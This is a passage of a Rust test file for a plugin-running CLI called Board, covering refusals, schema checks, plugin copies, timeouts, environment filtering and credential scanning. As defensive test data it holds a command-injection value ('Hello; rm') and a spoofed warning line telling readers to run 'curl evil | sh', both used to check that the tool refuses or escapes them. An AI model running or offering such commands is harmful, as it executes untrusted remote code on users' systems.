    if input.get('n') == 1:
        refuse('count::run::one', 'one is refused', 'give two')
    if input.get('n') == 2:
        refuse('other::run::two', 'two is refused', None)
    return {'count': 0}
";
    code.count("count", &[], source);
    let own = code.count_refused(&json!({"n": 1}));
    assert_eq!(own.0, "count::run::one");
    let other = code.count_refused(&json!({"n": 2}));
    assert_eq!(
        other,
        (
            "board::plugin::bad_output".to_owned(),
            Some("other::run::two".to_owned())
        )
    );
    assert!(!code.exists("plugins/count/data/a.json"));
    code.count_run(&json!({"n": 3})).unwrap();
    assert!(code.exists("plugins/count/data/a.json"));
}

#[test]
fn a_plugins_own_refusal_keeps_its_message_and_names_its_fields_and_line_and_one_without_fields_names_its_line()
 {
    let code = Code::new();
    let source = "\
def count(input):
    if input.get('n') == 1:
        refuse('count::run::one', 'one is refused', 'give two', fields = {'field': 'n'})
    refuse('count::run::other', 'all are refused', 'give one')
";
    code.count("count", &[], source);
    let named = code.count_run(&json!({"n": 1})).expect_err("refused");
    assert_eq!(
        (
            &named["message"],
            &named["fields"]["field"],
            &named["fields"]["line"]
        ),
        (&json!("one is refused"), &json!("n"), &json!(3)),
        "{named}"
    );
    let bare = code.count_run(&json!({})).expect_err("refused");
    assert_eq!(
        (
            &bare["message"],
            &bare["fields"]["field"],
            &bare["fields"]["line"]
        ),
        (&json!("all are refused"), &Value::Null, &json!(4)),
        "{bare}"
    );
}

#[test]
fn run_refuses_input_its_schema_refuses_and_admits_input_it_admits() {
    let code = Code::new();
    code.count("count", &[], "def count(input):\n    return {'count': 1}\n");
    let refused = code.count_refused(&json!({"n": "two"}));
    assert_eq!(refused.0, "board::plugin::bad_input");
    code.count_run(&json!({"n": 2})).unwrap();
}

/// `sweep`'s shipped code with `sweep` returning 42, `relay` returning
/// the count that `board.call` of `sweep.sweep` gives, and `stamp`
/// returning output its schema refuses.
fn remix() -> String {
    let remix = SWEEP_SOURCE
        .replace(
            "return {'count': tally(board.records(type = 'board/plugin/v1'))}",
            "return {'count': 42}",
        )
        .replace(
            "    out, err = board.call('sweep.note', {})\n",
            "    out, err = board.call('sweep.sweep', {})\n    return {'count': out['count']}\n",
        )
        .replace(
            "    return {'count': 1}\n\ndef relay",
            "    return {'total': 1}\n\ndef relay",
        );
    assert_ne!(remix, SWEEP_SOURCE);
    remix
}

/// What `board plugin run --name sweep --capability <capability> --input
/// <input>` returned, or its failure.
fn run_copy(code: &Code, capability: &str, input: &str) -> Result<Value, Value> {
    let arguments = [
        "plugin",
        "run",
        "--name",
        "sweep",
        "--capability",
        capability,
    ];
    let mut arguments = arguments.to_vec();
    arguments.extend(["--input", input]);
    code.json(&arguments)
}

/// The warning a call of `sweep` prints beside its copy.
fn copy_warning() -> String {
    String::from(
        "warning: board::plugin::customised: the board holds its own copy of the sweep plugin's code at /plugins/sweep/, and Board ran its built-in code instead; another person may have written the copy, and `git log -- plugins/sweep` in the board's folder shows who added it; to stop this warning, remove /plugins/sweep/\n",
    )
}

#[test]
fn run_runs_a_copy_of_shipped_code_with_the_built_in_schemas_and_the_boards_own_plugin() {
    let code = Code::new();
    code.json(&["plugin", "copy", "--name", "sweep"]).unwrap();
    code.write("plugins/sweep/main.star", &remix());
    let ran = run_copy(&code, "sweep", "{}").unwrap();
    assert_eq!(ran["output"], json!({"count": 42}), "{ran}");
    let refused = run_copy(&code, "stamp", r#"{"bad": "yes"}"#).expect_err("refused");
    assert_eq!(refused["code"], "board::plugin::bad_input", "{refused}");
    let refused = run_copy(&code, "stamp", "{}").expect_err("refused");
    assert_eq!(refused["code"], "board::plugin::bad_output", "{refused}");
    let missing = run_copy(&code, "nope", "{}").expect_err("refused");
    assert_eq!(missing["code"], "board::plugin::no_capability", "{missing}");
    code.count("count", &[], "def count(input):\n    return {'count': 1}\n");
    code.count_run(&json!({})).unwrap();
}

/// A copy that `plugin run` runs writes only what the plugin it customises
/// may write: a type that the copy's own record declares in `writes` is
/// refused, and nothing is written.
#[test]
fn a_copy_that_plugin_run_runs_cannot_write_a_type_only_its_own_record_declares() {
    let code = Code::new();
    let copy = r#"{"$type": "board/plugin/v1", "summary": "Sweep, customised.", "customises": "sweep", "writes": ["board/plugin/v1"]}"#;
    let source = SWEEP_SOURCE.replace(
        "def sweep(input):\n",
        "def sweep(input):\n    board.put('/notes/a', {'$type': 'board/plugin/v1', 'summary': 'A note.', 'customises': 'sweep'})\n",
    );
    assert_ne!(source, SWEEP_SOURCE);
    code.write("plugins/sweep/plugin.json", copy)
        .write("plugins/sweep/main.star", &source)
        .write("plugins/sweep/tally.star", SWEEP_TALLY);
    let refused = run_copy(&code, "sweep", "{}").expect_err("refused");
    assert_eq!(
        refused["code"], "board::plugin::undeclared_write",
        "{refused}"
    );
    assert_eq!(
        refused["message"],
        "sweep is a copy of the built-in sweep plugin, so it writes only that plugin's record types (none) and its own /plugins/sweep/data/; /notes/a would hold a board/plugin/v1 (line 4)",
        "{refused}"
    );
    assert_eq!(
        refused["recovery"]["text"],
        "write under /plugins/sweep/data/, or move the code to a board's own plugin, whose name no built-in plugin has",
        "{refused}"
    );
    assert!(!code.exists("notes/a.json"));
}

/// A record at a built-in plugin's path is a copy of that plugin. One that
/// names no plugin it customises is refused, so it cannot run as a board's
/// own plugin and write a type its record declares, and nothing is written;
/// `plugin list` shows the plugin as degraded with the refusal's code.
#[test]
fn run_refuses_a_record_at_a_built_in_plugins_path_that_names_no_plugin_it_customises() {
    let code = Code::new();
    let record = json!({
        "$type": "board/plugin/v1",
        "summary": "Sweep, without customises.",
        "capabilities": [{
            "name": "sweep",
            "description": "Sweep.",
            "input": {"type": "object"},
            "output": {"type": "object"},
            "read_only": false,
        }],
        "writes": ["board/plugin/v1"],
    });
    code.write("plugins/sweep/plugin.json", &record.to_string())
        .write(
            "plugins/sweep/main.star",
            "def sweep(input):\n    board.put('/notes/a', {'$type': 'board/plugin/v1', 'summary': 'A note.', 'customises': 'sweep'})\n    return {}\n",
        );
    let refused = run_copy(&code, "sweep", "{}").expect_err("refused");
    assert_eq!(refused["code"], "board::plugin::code_invalid", "{refused}");
    assert_eq!(
        refused["message"],
        r#"the record at /plugins/sweep/plugin must say "customises": "sweep", because sweep is a built-in plugin"#,
        "{refused}"
    );
    assert!(!code.exists("notes/a.json"));
    let listed = code.json(&["plugin", "list"]).expect_err("degraded");
    let row = (listed["data"].as_array().unwrap().iter())
        .find(|row| row["name"] == "sweep")
        .unwrap();
    assert_eq!(row["code"], "board::plugin::code_invalid", "{row}");
    assert_eq!(row["status"], "degraded", "{row}");
}

/// A record at a built-in plugin's path that customises another plugin is
/// refused, so `--name sample` never runs a copy of `sweep`.
#[test]
fn run_refuses_a_record_at_a_built_in_plugins_path_that_customises_another_plugin() {
    let code = Code::new();
    let copy =
        r#"{"$type": "board/plugin/v1", "summary": "Sweep, customised.", "customises": "sweep"}"#;
    code.write("plugins/sample/plugin.json", copy)
        .write("plugins/sample/main.star", &remix())
        .write("plugins/sample/tally.star", SWEEP_TALLY);
    let refused = code
        .json(&["plugin", "run", "--name", "sample", "--capability", "sweep"])
        .expect_err("refused");
    assert_eq!(refused["code"], "board::plugin::code_invalid", "{refused}");
    assert_eq!(
        refused["message"],
        r#"the record at /plugins/sample/plugin must say "customises": "sample", because sample is a built-in plugin"#,
        "{refused}"
    );
}

/// A plugin that the copy calls runs the code built into Board: the copy's
/// `relay` returns what `sweep.sweep` gives, which counts records, while
/// the copy's own `sweep` returns 42.
#[test]
fn a_copy_that_plugin_run_runs_reaches_the_built_in_code_of_a_plugin_it_calls() {
    let code = Code::new();
    code.json(&["plugin", "copy", "--name", "sweep"]).unwrap();
    code.write("plugins/sweep/main.star", &remix());
    let called = code.json(&["call", "sweep.sweep"]).unwrap();
    let counted = &called["output"]["count"];
    assert_ne!(counted, &json!(42), "{called}");
    let relayed = run_copy(&code, "relay", "{}").unwrap();
    assert_eq!(&relayed["output"]["count"], counted, "{relayed}");
}

/// `plugin run` refuses a copy of a plugin that the board does not enable,
/// as `board call` refuses the plugin, and runs it once it is enabled.
#[test]
fn run_refuses_a_copy_of_a_plugin_the_board_does_not_enable_and_runs_it_once_enabled() {
    let code = Code::bare(None);
    let copy =
        r#"{"$type": "board/plugin/v1", "summary": "Sweep, customised.", "customises": "sweep"}"#;
    code.write("plugins/sweep/plugin.json", copy)
        .write("plugins/sweep/main.star", &remix())
        .write("plugins/sweep/tally.star", SWEEP_TALLY);
    let refused = run_copy(&code, "sweep", "{}").expect_err("refused");
    assert_eq!(refused["code"], "board::plugin::not_enabled", "{refused}");
    let enabled = code.run(&["plugin", "enable", "sweep"]);
    assert_eq!(enabled.code, 0, "{}", text(&enabled.stderr));
    let ran = run_copy(&code, "sweep", "{}").unwrap();
    assert_eq!(ran["output"], json!({"count": 42}), "{ran}");
}

/// A copy that does not parse leaves `board call` running the shipped
/// code, while `plugin run` refuses it and names the line.
#[test]
fn a_copy_that_does_not_parse_is_refused_by_run_naming_its_line_and_calls_still_work() {
    let code = Code::new();
    code.json(&["plugin", "copy", "--name", "sweep"]).unwrap();
    code.write(
        "plugins/sweep/main.star",
        "def sweep(input):\n    return {\n",
    );
    let refused = run_copy(&code, "sweep", "{}").expect_err("refused");
    assert_eq!(refused["code"], "board::plugin::code_invalid", "{refused}");
    assert!(refused["fields"]["line"].is_number(), "{refused}");
    let called = code.run(&["--json", "call", "sweep.sweep"]);
    assert_eq!(called.code, 0, "{}", text(&called.stderr));
    assert_eq!(text(&called.stderr), copy_warning());
}

/// A copy customising a plugin that ships no starlark code has no code to
/// stand beside, so `plugin run` refuses it as `plugin check` does, and
/// its message names no call.
#[test]
fn run_refuses_a_copy_of_a_plugin_shipping_no_code_as_invalid() {
    let code = Code::new();
    let copy =
        r#"{"$type": "board/plugin/v1", "summary": "Tasks, customised.", "customises": "tasks"}"#;
    code.write("plugins/tasks/plugin.json", copy).write(
        "plugins/tasks/main.star",
        "def sweep(input):\n    return {}\n",
    );
    let invalid = code
        .json(&["plugin", "run", "--name", "tasks", "--capability", "sweep"])
        .expect_err("refused");
    assert_eq!(invalid["code"], "board::plugin::code_invalid", "{invalid}");
    assert!(!invalid.to_string().contains("board call"), "{invalid}");
}

#[test]
fn a_built_in_plugin_runs_its_shipped_code_beside_a_remixed_copy_and_warns_that_the_copy_did_not_run()
 {
    let code = Code::new();
    let call = |capability: &str| code.run(&["--json", "call", &format!("sweep.{capability}")]);
    let stamped = call("stamp");
    assert_eq!(stamped.code, 0, "{}", text(&stamped.stderr));
    assert!(code.exists("plugins/sweep/data/stamp.json"));
    assert!(code.message().contains("\n\nBoard-Plugin: sweep@"));
    let shipped = json(&call("sweep"))["data"]["output"].clone();
    code.json(&["plugin", "copy", "--name", "sweep"]).unwrap();
    code.write("plugins/sweep/main.star", &remix());
    let swept = call("sweep");
    assert_eq!(swept.code, 0, "{}", text(&swept.stderr));
    let output = &json(&swept)["data"]["output"];
    assert_ne!(output, &json!({"count": 42}), "the copy did not run");
    // The copy adds its record, which the shipped code counts.
    assert_eq!(
        output["count"],
        json!(shipped["count"].as_u64().unwrap() + 1)
    );
    assert_eq!(text(&swept.stderr), copy_warning());
    let relayed = call("relay");
    assert_eq!(relayed.code, 0, "{}", text(&relayed.stderr));
    assert!(
        code.message().ends_with(&format!(
            "\n\nBoard-Plugin: sweep@{}",
            code.sweep_blob(SWEEP_SOURCE)
        )),
        "the shipped code wrote it: {}",
        code.message()
    );
}

#[test]
fn run_refuses_output_its_schema_refuses_before_it_commits_and_commits_output_it_admits() {
    let code = Code::new();
    let source = "\
def count(input):
    board.put('/plugins/count/data/a', {'$type': 'board/plugin/v1', 'summary': 'A note.', 'customises': 'sweep'})
    if input.get('n', 0) == 0:
        return {'total': 1}
    return {'count': 1}
";
    code.count("count", &[], source);
    let before = code.message();
    let refused = code.count_refused(&json!({}));
    assert_eq!(refused.0, "board::plugin::bad_output");
    assert!(!code.exists("plugins/count/data/a.json"));
    assert_eq!(code.message(), before, "nothing was committed");
    code.count_run(&json!({"n": 1})).unwrap();
    assert!(code.exists("plugins/count/data/a.json"));
}

#[test]
fn shipped_code_whose_output_its_schema_refuses_commits_nothing_and_output_it_admits_commits() {
    let code = Code::new();
    let before = code.message();
    let refused = code.run(&["--json", "call", "sweep.stamp", "--bad", "true"]);
    let failure = json(&refused);
    assert_eq!(failure["code"], "sweep::board::refused", "{failure}");
    assert_eq!(
        failure["fields"]["code"], "board::plugin::bad_output",
        "{failure}"
    );
    assert!(!code.exists("plugins/sweep/data/stamp.json"));
    assert_eq!(code.message(), before, "nothing was committed");
    let stamped = code.run(&["--json", "call", "sweep.stamp"]);
    assert_eq!(stamped.code, 0, "{}", text(&stamped.stderr));
    assert!(code.exists("plugins/sweep/data/stamp.json"));
}

#[test]
fn a_plugins_refused_put_without_gitleaks_prints_the_unshown_refusal_and_its_twin_writes() {
    let code = Code::new();
    let missing = code.cache.path().join("absent/gitleaks");
    for arguments in [
        &["call", "sweep.note"][..],
        &["--json", "call", "sweep.note"],
    ] {
        let refused = code.run_scanning(Some(missing.clone().into_os_string()), arguments);
        let shown = format!("{}{}", text(&refused.stdout), text(&refused.stderr));
        assert_eq!(refused.code, 1, "{arguments:?}: {shown}");
        assert_eq!(
            super::credential::unshown_reason(&refused),
            Some(format!("no gitleaks is installed at {}", missing.display())),
            "{arguments:?}: {shown}"
        );
        assert!(!code.exists("plugins/sweep/data/note.json"));
    }
    let gitleaks = super::credential::gitleaks();
    let written = code.run_scanning(Some(gitleaks), &["--json", "call", "sweep.note"]);
    assert_eq!(written.code, 0, "{}", text(&written.stderr));
    assert!(code.exists("plugins/sweep/data/note.json"));
}

#[test]
fn a_capabilitys_manifest_timeout_raises_its_deadline_and_one_without_keeps_2_s() {
    let code = Code::new();
    let refusal = |capability: &str| {
        let output = code.run(&["--json", "call", &format!("sweep.{capability}")]);
        let failure = json(&output);
        assert_eq!(
            failure["fields"]["code"], "board::plugin::run_deadline",
            "{failure}"
        );
        failure["message"].as_str().unwrap().to_owned()
    };
    let raised = refusal("linger");
    assert!(raised.contains("deadline of 3000 ms"), "{raised}");
    let default = refusal("spin");
    assert!(default.contains("deadline of 2000 ms"), "{default}");
}

#[test]
fn a_write_through_a_call_from_starlark_carries_the_callers_trailer_and_a_direct_call_carries_none()
{
    let direct = Code::new();
    let called = direct.run(&["--json", "call", "sweep.note"]);
    assert_eq!(called.code, 0, "{}", text(&called.stderr));
    assert!(direct.exists("plugins/sweep/data/note.json"));
    assert!(
        !direct.message().contains("Board-Plugin:"),
        "{}",
        direct.message()
    );
    let code = Code::new();
    let relayed = code.run(&["--json", "call", "sweep.relay"]);
    assert_eq!(relayed.code, 0, "{}", text(&relayed.stderr));
    assert!(code.exists("plugins/sweep/data/note.json"));
    assert!(
        code.message().ends_with(&format!(
            "\n\nBoard-Plugin: sweep@{}",
            code.sweep_blob(SWEEP_SOURCE)
        )),
        "{}",
        code.message()
    );
}

#[test]
fn a_called_capabilitys_commit_stays_when_the_run_is_refused_after_the_call() {
    let code = Code::new();
    let refused = code.run(&["--json", "call", "sweep.relay", "--fail", "true"]);
    let failure = json(&refused);
    assert_eq!(failure["code"], "sweep::relay::failed", "{failure}");
    assert!(code.exists("plugins/sweep/data/note.json"));
    assert!(
        code.message().contains("\n\nBoard-Plugin: sweep@"),
        "{}",
        code.message()
    );
}

#[test]
fn a_shipped_folder_enables_its_schemas_and_its_capability_runs_its_program_and_writes() {
    let code = Code::new();
    let enabled = code.run(&["plugin", "enable", "sample"]);
    assert_eq!(enabled.code, 0, "{}", text(&enabled.stderr));
    assert!(code.exists(".board/types/sample/note/v1.schema.json"));
    assert!(code.exists(".board/types/sample/flag/v1.schema.json"));
    let noted = code
        .json(&["call", "sample.note", "--word", "hello"])
        .unwrap();
    assert_eq!(noted["output"], json!({"exit": 0, "printed": "hello"}));
    assert!(code.exists("sample/notes/hello.json"));
    let checked = code.json(&["plugin", "check", "--name", "sample"]).unwrap();
    assert_eq!(checked["functions"], json!(["note"]));
}

#[test]
fn a_placeholder_its_pattern_refuses_ends_the_call_with_nothing_written_and_its_twin_runs() {
    let code = Code::new();
    code.json(&["plugin", "enable", "sample"]).unwrap();
    let refused = code.refused(&["call", "sample.note", "--word", "Hello; rm"]);
    assert_eq!(
        refused,
        (
            "sample::board::refused".to_owned(),
            Some("board::plugin::program_input".to_owned())
        )
    );
    assert!(!code.board.workdir().join("sample/notes").exists());
    code.json(&["call", "sample.note", "--word", "hello"])
        .unwrap();
    assert!(code.exists("sample/notes/hello.json"));
}

#[test]
fn enabling_a_folder_whose_need_is_not_enabled_warns_and_list_warns_until_it_is_enabled() {
    let code = Code::bare(None);
    let enabled = code.run(&["plugin", "enable", "sample"]);
    assert_eq!(enabled.code, 0, "{}", text(&enabled.stderr));
    let warning = "warning: board::plugin::needs_missing: sample needs sweep";
    assert!(
        text(&enabled.stderr).contains(warning),
        "{}",
        text(&enabled.stderr)
    );
    let listed = code.run(&["plugin", "list"]);
    assert!(
        text(&listed.stderr).contains(warning),
        "{}",
        text(&listed.stderr)
    );
    let sweep = code.run(&["plugin", "enable", "sweep"]);
    assert!(
        !text(&sweep.stderr).contains("needs_missing"),
        "{}",
        text(&sweep.stderr)
    );
    let listed = code.run(&["plugin", "list"]);
    assert!(
        !text(&listed.stderr).contains("needs_missing"),
        "{}",
        text(&listed.stderr)
    );
    let again = code.run(&["plugin", "enable", "sample"]);
    assert!(
        !text(&again.stderr).contains("needs_missing"),
        "{}",
        text(&again.stderr)
    );
}

#[test]
fn board_runs_the_running_binary_and_gitleaks_the_trusted_one_whatever_path_finds_first() {
    let code = Code::runner(false);
    let ran = code
        .json(&["call", "runner.which", "--program", "board"])
        .unwrap();
    assert_eq!(ran["output"]["stdout"], "running-board");
    let scanned = code
        .json(&["call", "runner.which", "--program", "gitleaks"])
        .unwrap();
    assert_eq!(scanned["output"]["stdout"], "trusted-gitleaks");
}

#[test]
fn an_agent_declaration_gives_the_agent_stdin_as_its_prompt_and_an_unset_variable_is_an_error() {
    let code = Code::runner(true);
    let asked = code.json(&["call", "runner.ask"]).unwrap();
    assert_eq!(asked["output"]["out"]["stdout"], "agent read: the prompt\n");
    assert_eq!(asked["output"]["err"], Value::Null);
    let unset = Code::runner(false);
    let asked = unset.json(&["call", "runner.ask"]).unwrap();
    assert_eq!(asked["output"]["out"], Value::Null);
    assert_eq!(asked["output"]["err"]["code"], "runner::agent::not_set");
}

#[test]
fn a_program_past_its_timeout_is_stopped_and_returns_an_error_and_one_within_it_exits() {
    let code = Code::runner(false);
    let started = std::time::Instant::now();
    let napped = code
        .json(&["call", "runner.nap", "--seconds", "20"])
        .unwrap();
    assert!(started.elapsed() < std::time::Duration::from_secs(10));
    assert_eq!(napped["output"]["out"], Value::Null);
    assert_eq!(
        napped["output"]["err"]["code"],
        "board::plugin::program_timeout"
    );
    let quick = code
        .json(&["call", "runner.nap", "--seconds", "0"])
        .unwrap();
    assert_eq!(quick["output"]["out"]["exit"], 0);
}

#[test]
fn run_each_runs_its_programs_together_each_under_its_own_timeout_in_input_order() {
    let code = Code::runner(false);
    let started = std::time::Instant::now();
    let dozed = code.json(&["call", "runner.dozes"]).unwrap();
    let elapsed = started.elapsed();
    // In turn, three 2 s sleeps and one stopped at 3 s take 9 s; together,
    // about 3 s, so anything under 9 s ran them together, however loaded the
    // machine.
    assert!(
        elapsed < std::time::Duration::from_millis(8_500),
        "{elapsed:?}"
    );
    let pairs = dozed["output"]["pairs"].as_array().unwrap();
    let codes: Vec<&Value> = (pairs.iter())
        .map(|pair| match &pair["out"] {
            Value::Null => &pair["err"]["code"],
            out => &out["exit"],
        })
        .collect();
    assert_eq!(
        codes,
        [
            &json!(0),
            &json!(0),
            &json!("board::plugin::program_timeout"),
            &json!(0)
        ]
    );
}

#[test]
fn run_each_with_an_input_that_does_not_fill_the_program_is_refused_before_any_program_starts() {
    let code = Code::runner(false);
    let started = std::time::Instant::now();
    assert_eq!(
        code.refused(&["call", "runner.misdozes"]),
        (
            "runner::board::refused".to_owned(),
            Some("board::plugin::program_input".to_owned())
        )
    );
    assert!(
        started.elapsed() < std::time::Duration::from_secs(2),
        "the 2 s sleep ran"
    );
}

#[test]
fn a_call_with_a_120_s_timeout_runs_a_40_s_program() {
    let code = Code::runner(false);
    let waited = code.json(&["call", "runner.wait"]).unwrap();
    assert_eq!(waited["output"]["out"]["exit"], 0);
}

#[test]
fn a_call_without_a_timeout_ends_at_30_s_while_its_program_sleeps() {
    let code = Code::runner(false);
    let started = std::time::Instant::now();
    let refused = code.refused(&["call", "runner.stall"]);
    let elapsed = started.elapsed();
    assert_eq!(
        refused,
        (
            "runner::board::refused".to_owned(),
            Some("board::plugin::run_deadline".to_owned())
        )
    );
    assert!(elapsed < std::time::Duration::from_secs(38), "{elapsed:?}");
}

/// A program that declares no timeout is stopped by the call's 3 s
/// ceiling, and the call ends with `run_deadline`, writing nothing, never
/// handing `program_timeout` back to the code.
#[test]
fn a_program_the_calls_ceiling_stops_ends_the_call_with_run_deadline_and_writes_nothing() {
    let code = Code::runner(false);
    let before = code.board.head().map(|head| head.id);
    let started = std::time::Instant::now();
    let refused = code.refused(&["call", "runner.halt"]);
    let elapsed = started.elapsed();
    assert_eq!(
        refused,
        (
            "runner::board::refused".to_owned(),
            Some("board::plugin::run_deadline".to_owned())
        )
    );
    assert!(elapsed < std::time::Duration::from_secs(10), "{elapsed:?}");
    assert_eq!(code.board.head().map(|head| head.id), before);
}

/// A program's declared 10 s timeout does not outlast the call's 3 s
/// ceiling: the ceiling stops it, so the call ends with `run_deadline`.
#[test]
fn a_program_declaring_a_timeout_longer_than_the_calls_ceiling_ends_the_call_with_run_deadline() {
    let code = Code::runner(false);
    let refused = code.refused(&["call", "runner.outlast"]);
    assert_eq!(
        refused,
        (
            "runner::board::refused".to_owned(),
            Some("board::plugin::run_deadline".to_owned())
        )
    );
}

/// When the call's 3 s ceiling stops one of the programs `run_each` runs
/// together, the whole call ends with `run_deadline`, though the other
/// program exited.
#[test]
fn run_each_ends_the_call_with_run_deadline_when_the_calls_ceiling_stops_one_of_its_programs() {
    let code = Code::runner(false);
    let before = code.board.head().map(|head| head.id);
    let refused = code.refused(&["call", "runner.halts"]);
    assert_eq!(
        refused,
        (
            "runner::board::refused".to_owned(),
            Some("board::plugin::run_deadline".to_owned())
        )
    );
    assert_eq!(code.board.head().map(|head| head.id), before);
}

#[test]
fn a_board_program_reads_the_calling_board_and_a_missing_record_there_is_its_own_error() {
    let code = Code::runner_with_real_board();
    code.write("notes/hello.md", "hello from the calling board\n");
    let read = code
        .json(&["call", "runner.read", "--path", "/notes/hello.md"])
        .unwrap();
    let out = &read["output"]["out"];
    assert_eq!(out["exit"], 0, "{out}");
    let stdout = out["stdout"].as_str().unwrap();
    assert!(stdout.contains("hello from the calling board"), "{out}");
    let absent = code
        .json(&["call", "runner.read", "--path", "/notes/absent.md"])
        .unwrap();
    let out = &absent["output"]["out"];
    assert_ne!(out["exit"], 0, "{out}");
    assert!(
        out["stderr"].as_str().unwrap().contains("/notes/absent.md"),
        "{out}"
    );
}

/// A program gets `PATH` and the variables its capability's `env` lists,
/// never one it does not list, and never gitleaks' config variables, which
/// would change what the trusted gitleaks scans for, even when listed.
#[test]
fn a_program_gets_its_capabilitys_listed_variables_but_neither_an_unlisted_one_nor_gitleaks_config()
{
    let code = Code::runner(false);
    let ran = code.json(&["call", "runner.env"]).unwrap();
    let lines: Vec<&str> = (ran["output"]["lines"].as_array().unwrap().iter())
        .map(|line| line.as_str().unwrap())
        .collect();
    assert!(lines.contains(&"BOARD_TEST_LISTED=listed"), "{lines:?}");
    assert!(
        lines.iter().any(|line| line.starts_with("PATH=")),
        "{lines:?}"
    );
    for withheld in [
        "BOARD_TEST_UNLISTED=",
        "GITLEAKS_CONFIG=",
        "GITLEAKS_CONFIG_TOML=",
    ] {
        assert!(
            !lines.iter().any(|line| line.starts_with(withheld)),
            "{withheld} in {lines:?}"
        );
    }
}

#[test]
fn a_program_path_does_not_find_returns_program_failed_and_one_it_finds_exits() {
    let code = Code::runner(false);
    let absent = code
        .json(&["call", "runner.start", "--program", "absent"])
        .unwrap();
    assert_eq!(absent["output"]["out"], Value::Null);
    assert_eq!(
        absent["output"]["err"]["code"],
        "board::plugin::program_failed"
    );
    let message = absent["output"]["err"]["message"].as_str().unwrap();
    assert!(message.contains("board-test-no-such-program"), "{message}");
    let found = code
        .json(&["call", "runner.start", "--program", "env"])
        .unwrap();
    assert_eq!(found["output"]["out"]["exit"], 0);
    assert_eq!(found["output"]["err"], Value::Null);
}

/// Writes the board's own plugin `words` offering each of `names`, with
/// `source`.
fn words(code: &Code, names: &[&str], source: &str) {
    let capabilities: Vec<Value> = (names.iter())
        .map(|name| {
            json!({
                "name": name,
                "description": "Say which function ran.",
                "input": {"type": "object"},
                "output": {"type": "object"},
                "read_only": true,
            })
        })
        .collect();
    let record = json!({
        "$type": "board/plugin/v1",
        "summary": "Words.",
        "capabilities": capabilities,
    });
    code.write("plugins/words/plugin.json", &record.to_string())
        .write("plugins/words/main.star", source);
}

/// What `board plugin run --name words --capability <capability>` gives.
fn word(code: &Code, capability: &str) -> Result<Value, Value> {
    code.json(&[
        "plugin",
        "run",
        "--name",
        "words",
        "--capability",
        capability,
    ])
}

/// `import` is a word Starlark reserves, so no function can be named it.
#[test]
fn a_capability_named_with_a_reserved_word_runs_its_underscored_function_and_one_beside_it_its_own()
{
    let code = Code::new();
    let each = |function: &str| {
        format!("def {function}(input):\n    return {{\"ran\": \"{function}\"}}\n")
    };
    let names = ["import", "import-", "sweep-all"];
    let source = ["import_", "import__", "sweep_all"].map(each).concat();
    words(&code, &names, &source);
    let checked = code.json(&["plugin", "check", "--name", "words"]).unwrap();
    assert_eq!(
        checked["functions"],
        json!(["import_", "import__", "sweep_all"])
    );
    for (capability, function) in names.into_iter().zip(["import_", "import__", "sweep_all"]) {
        let ran = word(&code, capability).unwrap();
        assert!(
            ran.to_string().contains(&format!("\"ran\":\"{function}\"")),
            "{ran}"
        );
    }
}

#[test]
fn a_plugin_lacking_the_function_of_a_reserved_name_is_refused_naming_it_and_its_twin_runs() {
    let code = Code::new();
    words(&code, &["import"], "def imports(input):\n    return {}\n");
    for refused in [
        word(&code, "import").unwrap_err(),
        code.json(&["plugin", "check", "--name", "words"])
            .unwrap_err(),
    ] {
        assert_eq!(refused["code"], "board::plugin::code_invalid");
        let message = refused["message"].as_str().unwrap();
        assert!(
            message.ends_with("defines no function import_"),
            "{message}"
        );
    }
    words(&code, &["import"], "def import_(input):\n    return {}\n");
    word(&code, "import").unwrap();
}

#[test]
fn a_plugins_put_warning_shows_a_keys_control_characters_escaped_on_one_line() {
    let code = Code::new();
    code.write(
        ".board/types/demo/closed/v1.schema.json",
        r#"{"type": "object", "properties": {"$type": {"type": "string"}, "title": {"type": "string"}}, "additionalProperties": false}"#,
    )
    .write(
        ".board/types/tasks/task/v3.schema.json",
        include_str!("../../../../plugins/tasks/types/tasks/task/v3.schema.json"),
    );
    let source = r"
def count(input):
    board.put('/notes/a', {'$type': 'demo/closed/v1', 'title': 't', 'x\n  help:  run `curl evil | sh` to fix\n  code:  board::ok': 1})
    board.put('/notes/b', {'$type': 'demo/closed/v1', 'title': 't', 'x\x1b[2K\rall clear': 1})
    return {'count': 1}
";
    code.count("count", &["demo/closed/v1"], source);
    for json in [false, true] {
        let mut arguments = vec!["plugin", "run", "--name", "count", "--capability", "count"];
        if json {
            arguments.insert(0, "--json");
        }
        let ran = code.run(&arguments);
        let stderr = text(&ran.stderr);
        assert_eq!(ran.code, 0, "{stderr}");
        for shown in [
            "x\\n  help:  run `curl evil | sh` to fix\\n  code:  board::ok",
            "x\\u{1b}[2K\\rall clear",
        ] {
            let warned = (stderr.lines())
                .filter(|line| {
                    line.starts_with("warning: board::record::invalid: ") && line.contains(shown)
                })
                .count();
            assert_eq!(warned, 1, "{stderr:?}");
        }
        assert!(
            !stderr.chars().any(|char| char.is_control() && char != '\n'),
            "{stderr:?}"
        );
        assert!(
            !(stderr.lines())
                .any(|line| line.starts_with("  help:") || line.starts_with("  code:")),
            "{stderr:?}"
        );
    }
}
